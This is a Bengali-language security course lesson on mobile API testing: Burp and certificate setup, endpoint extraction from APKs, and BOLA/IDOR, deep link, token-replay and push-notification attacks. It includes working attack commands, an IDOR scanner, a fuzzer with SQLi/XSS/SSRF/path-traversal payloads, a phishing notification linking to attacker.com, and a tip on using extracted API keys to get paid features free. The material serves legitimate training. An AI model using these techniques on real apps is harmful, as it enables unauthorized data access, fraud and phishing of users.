# ক্লাস ০৮: Mobile API Security — Burp Setup, Certificate Pinning, Deep Links 📡

> **লেভেল:** Intermediate-Advanced | **সময়:** ৪ ঘণ্টা | **পূর্বশর্ত:** ক্লাস ০৬-০৭

---

## 🎯 এই ক্লাসে যা শিখব

- Mobile app-এ Burp Suite proxy সেটআপ (Android + iOS)
- Certificate pinning bypass (সব method)
- API endpoint discovery from APK/IPA
- Mobile-specific vulnerabilities: BOLA, broken auth
- Deep link injection attacks
- Push notification abuse
- API key extraction from mobile apps
- Mobile API automation with scripts

---

## 📡 Mobile Burp Suite Setup

```bash
# ══════════════════════════════════════
# ANDROID BURP SETUP
# ══════════════════════════════════════
# Step 1: Configure Burp listener
# Burp → Proxy → Proxy Settings → Add Listener
# Bind: 0.0.0.0:8080 (all interfaces)

# Step 2: Configure Android WiFi proxy
# Settings → WiFi → Long press connected network → Modify Network
# Advanced → Proxy: Manual
# Proxy hostname: BURP_PC_IP
# Port: 8080

# Step 3: Install Burp certificate (Android 7+)
# On device browser: http://burpsuite (or http://BURP_IP:8080)
# Download → rename .der to .crt → install

# Android 7+: User certs NOT trusted for apps
# Fix: add to SYSTEM cert store (requires root):
adb shell
mount -o rw,remount /system
cp /storage/emulated/0/Download/burp-cert.crt /system/etc/security/cacerts/9a5ba575.0
chmod 644 /system/etc/security/cacerts/9a5ba575.0
# (hash must match cert hash, use openssl to compute)

# Or patch APK with network_security_config.xml (see class-06)

# ══════════════════════════════════════
# iOS BURP SETUP
# ══════════════════════════════════════
# Step 1: Same Burp listener setup as above

# Step 2: iOS WiFi → Manual proxy
# Host: Burp_IP, Port: 8080

# Step 3: Go to http://burpsuite in Safari → download cert
# Settings → General → VPN & Device Management → Install Profile
# Settings → General → About → Certificate Trust Settings → Trust Burp cert

# ══════════════════════════════════════
# ANDROID 13+ CERTIFICATE BYPASS
# ══════════════════════════════════════
# Modern Android makes it harder even with root
# Use: httptoolkit.tech (free, works even without root!)

# OR: Use VPN-based MitM (no proxy needed):
# mitmproxy as VPN:
mitmproxy --mode transparent
# Configure Android VPN to route through mitmproxy host
```

---

## 🔍 API Endpoint Discovery

```bash
# ══════════════════════════════════════
# FROM APK/IPA BINARY
# ══════════════════════════════════════
# Extract all URLs from APK:
jadx -d output app.apk
grep -rE "https?://[a-zA-Z0-9./_?=-]+" output/ --include="*.java" \
    | grep -v "android\|google\|schema" \
    | sort -u > endpoints.txt
cat endpoints.txt

# From binary strings (iOS):
strings App.app/App | grep -Eo "https?://[a-zA-Z0-9./_?=-]+" | sort -u

# Find API base URLs:
grep -rE '"https?://api\.[a-zA-Z]' output/ --include="*.java"
grep -rE '"BASE_URL|API_URL|SERVER_URL|ENDPOINT"' output/ --include="*.java" -A1

# ══════════════════════════════════════
# FROM NETWORK TRAFFIC
# ══════════════════════════════════════
# Use Burp → browse all app functionality
# Burp → Target → Site Map → right-click → Spider!

# Also: mitmproxy (easier to script):
pip3 install mitmproxy
mitmproxy -p 8080

# Or in dump mode (save traffic to file):
mitmdump -p 8080 -w capture.mitm
mitmproxy -r capture.mitm  # replay and analyze

# Extract unique endpoints from mitmdump:
mitmdump -r capture.mitm --set flow_detail=0 -q 2>&1 \
    | grep -Eo "https?://[^\"' ]+" | sort -u

# ══════════════════════════════════════
# HIDDEN API ENDPOINTS
# ══════════════════════════════════════
# Many apps have hidden/debug endpoints NOT in normal use!
# Look in source for:
grep -r "debug\|test\|dev\|admin\|internal\|staging" output/ \
    --include="*.java" | grep "http"

# Common hidden endpoints:
/api/v1/debug
/api/admin/
/api/v2/internal/users
/api/dev/reset
/health
/metrics
/swagger
/api-docs

# Wordlist-based API fuzzing:
ffuf -u "https://api.target.com/FUZZ" \
    -w /usr/share/wordlists/api_endpoints.txt \
    -H "Authorization: Bearer YOUR_TOKEN" \
    -H "Content-Type: application/json" \
    -fc 404
```

---

## 🐛 Mobile-Specific Vulnerabilities

```bash
# ══════════════════════════════════════
# BROKEN OBJECT LEVEL AUTHORIZATION (BOLA/IDOR)
# ══════════════════════════════════════
# Mobile apps often have more direct API calls
# Changing IDs → access other users' data!

# Example: GET /api/users/123/profile
# Change 123 → 124, 125... → other users' data!

# In Burp: Intruder → Sniper
# Position: /api/users/§123§/profile
# Payload: Numbers 1-1000
# Look for 200 responses → BOLA!

# ══════════════════════════════════════
# BROKEN FUNCTION LEVEL AUTHORIZATION
# ══════════════════════════════════════
# Mobile apps often expose admin functions
# Regular user token trying admin endpoints:
curl https://api.target.com/admin/users \
    -H "Authorization: Bearer REGULAR_USER_TOKEN"
# → If 200 → admin bypass!

# Try HTTP methods:
curl -X DELETE https://api.target.com/api/users/999 \
    -H "Authorization: Bearer USER_TOKEN"
# → If works → unauthorized delete!

# ══════════════════════════════════════
# API KEY EXTRACTION → REPLAY
# ══════════════════════════════════════
# Extract API key from APK:
grep -r "api_key\|apiKey\|API_KEY" output/ --include="*.java"
# Found: "api_key": "sk-abc123xyz"

# Now use it directly (bypass app-level controls):
curl https://api.target.com/premium/data \
    -H "X-API-Key: sk-abc123xyz"
# → Access paid features for free!

# ══════════════════════════════════════
# TOKEN LEAKAGE IN LOGS
# ══════════════════════════════════════
# adb logcat reveals tokens/session IDs!
adb logcat -s "App:*" | grep -i "token\|session\|auth\|bearer"

# Copy token → use in Burp:
curl https://api.target.com/account \
    -H "Authorization: Bearer LEAKED_TOKEN"

# ══════════════════════════════════════
# INSECURE DEEPLINKS
# ══════════════════════════════════════
# Deep link: myapp://reset-password?token=abc123
# If token is predictable / reusable:
adb shell am start -a android.intent.action.VIEW \
    -d "myapp://reset-password?token=abc123" com.example.app

# Try: access another user's reset link
adb shell am start -a android.intent.action.VIEW \
    -d "myapp://profile?userId=admin" com.example.app
# → Opens admin profile without auth?

# ══════════════════════════════════════
# PUSH NOTIFICATION ABUSE
# ══════════════════════════════════════
# If FCM (Firebase Cloud Messaging) token exposed:
# Attacker can send push notifications to ANY device!

# Get FCM token from APK (often in SharedPrefs or logs):
adb logcat | grep -i "fcm\|firebase\|token"
# Or from app's SharedPreferences

# Send fake notification (with server key from firebase):
curl https://fcm.googleapis.com/fcm/send \
    -H "Authorization: key=FIREBASE_SERVER_KEY" \
    -H "Content-Type: application/json" \
    -d '{
      "to": "DEVICE_FCM_TOKEN",
      "notification": {
        "title": "Security Alert",
        "body": "Your account was compromised. Click here: http://attacker.com"
      }
    }'
```

---

## 🤖 Mobile API Automation

```python
# ══════════════════════════════════════
# AUTO IDOR SCANNER FOR MOBILE APIs
# ══════════════════════════════════════
import requests
import json

BASE_URL = "https://api.target.com"
MY_TOKEN = "Bearer YOUR_TOKEN"
HEADERS = {"Authorization": MY_TOKEN, "Content-Type": "application/json"}
MY_USER_ID = 123

def check_idor(endpoint_template, id_range=range(1, 100)):
    vulns = []
    for uid in id_range:
        url = BASE_URL + endpoint_template.format(id=uid)
        r = requests.get(url, headers=HEADERS)

        if r.status_code == 200 and uid != MY_USER_ID:
            print(f"[IDOR!] {url} → {r.status_code} ({len(r.text)} bytes)")
            vulns.append({"url": url, "data": r.json()[:100]})

    return vulns

# Test endpoints:
check_idor("/api/v1/users/{id}/profile")
check_idor("/api/v1/orders/{id}")
check_idor("/api/v1/messages/{id}")
check_idor("/api/v1/payments/{id}")

# ══════════════════════════════════════
# API PARAMETER FUZZER
# ══════════════════════════════════════
import requests, json

def fuzz_api_params(url, token, params_to_fuzz):
    """Fuzz API parameters with interesting values"""
    payloads = [
        "' OR 1=1--",              # SQLi
        "{{7*7}}",                  # SSTI
        "../../../etc/passwd",      # Path traversal
        "1 OR 1=1",                # NoSQLi
        "<script>alert(1)</script>", # XSS
        "http://169.254.169.254/",  # SSRF
        None,                       # Null
        "",                         # Empty
        "a" * 10000,               # Buffer overflow test
    ]

    headers = {"Authorization": f"Bearer {token}", "Content-Type": "application/json"}

    for param in params_to_fuzz:
        for payload in payloads:
            data = {param: payload}
            r = requests.post(url, headers=headers, json=data)
            if r.status_code not in [400, 422] or len(r.text) > 500:
                print(f"[!] param={param}, payload={payload[:20]!r}")
                print(f"    Status: {r.status_code}, Body: {r.text[:100]}")
```

---

## 🎩 Pro Tips

```bash
# Tip 1: HTTPToolkit = no-root Android MitM!
# Download httpstoolkit.tech
# Connect via ADB → automatically installs CA
# Works on Android 10+ without root!

# Tip 2: Same certificate bypass works on iOS emulator
# iOS simulator trusts all certificates → no setup needed!
# Fastest testing: use iOS simulator

# Tip 3: Firebase realtime DB often misconfigured
# Find: project-id from strings in APK
# Test: https://project-id.firebaseio.com/.json
# OR: https://project-id-default-rtdb.firebaseio.com/.json
# If returns data → PUBLIC! Major bug bounty win!

# Tip 4: API versioning is goldmine
# Newer version has auth → old version doesn't!
# /api/v1/users → no auth (old)
# /api/v3/users → requires auth (new)
# Mobile apps often use old versions!

# Tip 5: Check .well-known/ endpoints
# https://target.com/.well-known/assetlinks.json    # Android deep links
# https://target.com/.well-known/apple-app-site-association # iOS deep links
# These reveal: app package names, URL schemes
```

---

## ✅ চেকলিস্ট

- [ ] Android-এ Burp proxy সেটআপ করেছি ও traffic intercept করেছি
- [ ] iOS-এ Burp CA install করেছি ও HTTPS intercept করেছি
- [ ] APK থেকে API endpoints extract করেছি
- [ ] IDOR/BOLA vulnerability check করেছি different user IDs দিয়ে
- [ ] Firebase misconfiguration test করেছি
- [ ] logcat দিয়ে token leak দেখেছি ও replay করেছি
- [ ] Deep link abuse করেছি unauthorized screen access করতে
- [ ] Auto IDOR scanner Python script চালিয়েছি
